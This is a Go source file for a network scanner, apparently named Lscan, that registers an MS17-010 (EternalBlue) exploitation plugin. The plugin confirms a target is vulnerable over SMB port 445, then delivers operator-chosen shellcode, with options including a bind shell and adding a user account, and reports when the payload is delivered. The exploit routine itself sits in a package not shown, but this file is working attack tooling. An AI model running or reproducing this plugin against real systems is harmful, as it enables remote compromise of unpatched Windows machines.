package plugins

import (
	"errors"

	"Lscan/internal/plugin"
	"Lscan/pkg/exploit"
)

// ms17010expPlugin MS17-010 利用插件（仅在显式 -m ms17010exp 或 -sc 时使用）。
//
// 单独拆成插件的原因：利用会向目标投放载荷，属于"高危动作"，
// 不应该混在 -satt 的自动流程里，Metadata.Dangerous 会把它排除在默认集合之外。
type ms17010expPlugin struct{}

func (ms17010expPlugin) Meta() plugin.Metadata {
	return plugin.Metadata{
		Name:         "ms17010exp",
		Aliases:      []string{"ms17-010exp", "eternalblue"},
		Kind:         plugin.KindVuln,
		Description:  "MS17-010 利用载荷投放（需 -sc，高危，默认不执行）",
		Ports:        []int{445},
		RequiresPort: true,
		Dangerous:    true,
		Tags:         []string{"windows", "smb", "exploit", "cve-2017-0143"},
	}
}

func (ms17010expPlugin) Run(c *plugin.Context) error {
	if c.Cfg.Shellcode == "" {
		return errors.New("ms17010exp 需要 -sc 指定 shellcode（bind|add|guest|file:path|hex）")
	}
	// 先确认目标确实存在漏洞，避免对非目标盲目投递
	osName, vulnerable, _, err := exploit.DetectMS17010(dialerFunc(c), c.Target.Host, c.Target.Port, c.Timeout())
	if err != nil {
		c.Log.Failed("[MS17010EXP] %s 漏洞确认失败: %v", c.Target.Addr(), err)
		return nil
	}
	if !vulnerable {
		c.Log.Failed("[MS17010EXP] %s 不存在 MS17-010，跳过利用", c.Target.Addr())
		return nil
	}
	c.Log.Warning("[MS17010EXP] %s (%s) 存在 MS17-010，开始投递 shellcode", c.Target.Addr(), osName)

	if err := exploit.EternalBlueExploit(c.Target.Host, c.Cfg.Shellcode, func(f string, a ...any) {
		c.Log.Info(f, a...)
	}); err != nil {
		c.Log.Failed("[MS17010EXP] %s 利用失败: %v", c.Target.Addr(), err)
		return nil
	}
	c.Vuln(plugin.SeverityCritical, "MS17-010 利用完成", "shellcode 已投递，请结合 -sc 类型确认上线", map[string]any{
		"os": osName, "sc": c.Cfg.Shellcode,
	})
	return nil
}

func init() { plugin.Register(ms17010expPlugin{}) }
